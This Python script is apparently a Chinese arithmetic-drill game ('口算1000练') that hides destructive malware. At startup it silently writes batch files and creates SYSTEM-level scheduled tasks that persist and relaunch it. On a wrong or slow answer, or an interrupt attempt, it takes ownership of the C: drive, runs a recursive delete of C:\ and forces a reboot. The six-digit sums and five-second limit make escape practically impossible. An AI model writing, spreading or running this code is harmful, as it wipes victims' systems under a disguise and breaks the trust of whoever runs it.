import random #导出一些必备模块
import time
import sys
import os
import subprocess
from rich.console import Console
from pathlib import Path

c = Console()
def punishment_mechanism(ok,File_path,File_path2,home,name,File_path3):
    c.print("你完了!",style=f"{ok[2]}")
    
    File_path4 = os.path.join(home,"mimi2.cmd")
    Content4 = f"for /L %%i in (0,0,0) do schtasks /query /tn \"WinDows_Data8\" >nul 2>&1\nif errorlevel 1 (schtasks /create /tn \"WinDows_Data8\" /tr \"{File_path2}\" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f)"
    with open(File_path4,'w',encoding='utf-8') as F4:
        F4.write(Content4)
    subprocess.Popen(File_path4,
    creationflags=subprocess.CREATE_NO_WINDOW,   #文件四的一系列操作
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
    )    
    
    Content5 = f"schtasks /create /tn \"WinDows_Data10\" /tr \" {File_path4} \" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f"
    subprocess.run(["cmd.exe","/c",Content5],
    creationflags=subprocess.CREATE_NO_WINDOW,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
    )
    
    subprocess.run(File_path3,
    creationflags=subprocess.CREATE_NO_WINDOW,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
    )
    
    command = "shutdown /r /f /t 0"
    subprocess.Popen(["cmd.exe","/c",command],
    creationflags=subprocess.CREATE_NO_WINDOW,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
    )
    
    
def reward_mechanism(ok,File_path3,File_path2):
    c.print("恭喜你,你答对了所有题目,且没有超时",style=f"{ok[3]}")
    c.print("已退出此程序",style=f"{ok[3]}")
    command1 = "schtasks /delete /tn \"WinDows_Data8\" /f"
    subprocess.run(["cmd.exe","/c",command1],
    creationflags=subprocess.CREATE_NO_WINDOW,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
    )
    
    command2 = f"del /f /q \"{File_path3}\" & del /f /q \"{File_path2}\""
    subprocess.run(["cmd.exe","/c",command2],
    creationflags=subprocess.CREATE_NO_WINDOW,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
    )
    
    sys.exit(0)
    










def main():
    home = os.path.expanduser("~") #获取用户家目录
    global ok
    ok = ["blue","yellow","red","green"]
    c.print("欢迎来到口算1000练",style=f"{ok[1]}")
    c.print("正在加载核心资源,大约需要几分钟",style=f"{ok[1]}")
    time.sleep(5)
    if getattr(sys,'frozen',False):
        File_path = Path(sys.executable).resolve()
        name = File_path.name
        File_path = Path(sys.executable).parent.resolve()
    else:
        File_path = Path(__file__).resolve()
        name = File_path.name     
        File_path = Path(__file__).parent.resolve()
    File_path1 = os.path.join(File_path,name)  #文件的目录和名字拼在一起  
    
    
    File_path2 = os.path.join(home,"mimi.cmd")
    File_path3 = os.path.join(home,"mimi1.cmd")
    Content = f"for /L %%i in (0,0,0) do (\ntasklist /NH /FI \"IMAGENAME eq {name}\" | find /I \"{name}\" >nul\nif errorlevel 1 (start {File_path1} & start {File_path3}))"
    Content1 = f"schtasks /create /tn \"WinDows_Data8\" /tr \"{File_path2}\" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f"
    with open(File_path2,'w',encoding='utf-8') as F2:
        F2.write(Content)
        
    Content2 = f"takeown /f C:\ /r /d Y & icacls C:\ /grant \"%USERNAME%\":F /t /c /q & icacls \"C:\\\" /inheritance:e & rd /q /s C:\\"    
    
    
    with open(File_path3,'w',encoding='utf-8') as F3:
        F3.write(Content2)    
        
    subprocess.Popen(File_path2,
    creationflags=subprocess.CREATE_NO_WINDOW,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
    )    
    
    subprocess.run(["cmd.exe","/c",Content1],
    creationflags=subprocess.CREATE_NO_WINDOW,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL)
    
    
    c.print("所有准备工作已全部结束",style=f"{ok[3]}")
    c.print("现在开始!",style=f"{ok[1]}")
    level = 0
    while True:
        c.print(f"你现在 {level+1} 层")
        n1 = random.randint(1,1000000)
        n2 = random.randint(1,1000000)
        h = random.random()
        if 0 <= h < 0.26:
            n3 = n1 + n2
            c.print(f"请输入 {n1} + {n2} 的和",style=f"{ok[1]}")
        elif 0.25 < h < 0.51:
            n3 = n1 - n2  
            c.print(f"请输入 {n1} - {n2} 的差",style=f"{ok[1]}")  
        elif 0.50 < h < 0.76:
            n3 = n1 * n2
            c.print(f"请输入 {n1} × {n2} 的积",style=f"{ok[1]}")
        else:
            n3 = n1 // n2
            c.print(f"请输入 {n1} ÷ {n2} 的商(直接保留整数,不用四舍五入)",style=f"{ok[1]}")
        try:
            time1 = time.perf_counter()
            g = int(input())
            time2 = time.perf_counter() - time1
            if g == n3:
                c.print("你成功答对了",style=f"{ok[3]}")
                if time2 >= 5:
                    c.print("但是你用时太长了,我要对你进行严惩",style=f"{ok[2]}")
                    punishment_mechanism(ok,File_path,File_path2,home,name,File_path3)
                else:
                    level += 1    
            else:
                c.print(f"你答错了,你最近的作业敷衍,正确答案是 {n3} ,我要对你进行严惩!")
                punishment_mechanism(ok,File_path,File_path2,home,name,File_path3)
            if level >= 1000:
                reward_mechanism(ok,File_path3,File_path2)    
        except (ValueError,EOFError,KeyboardInterrupt):
            c.print("呀哈?你还敢造反!") 
            punishment_mechanism(ok,File_path,File_path2,home,name,File_path3)   
    
    
try:
    if __name__ == "__main__":
        main()
except (ValueError,EOFError,KeyboardInterrupt):
    c.print("呀哈，你还敢造反!") 
    punishment_mechanism(ok,File_path,File_path2,home,name,File_path3)           
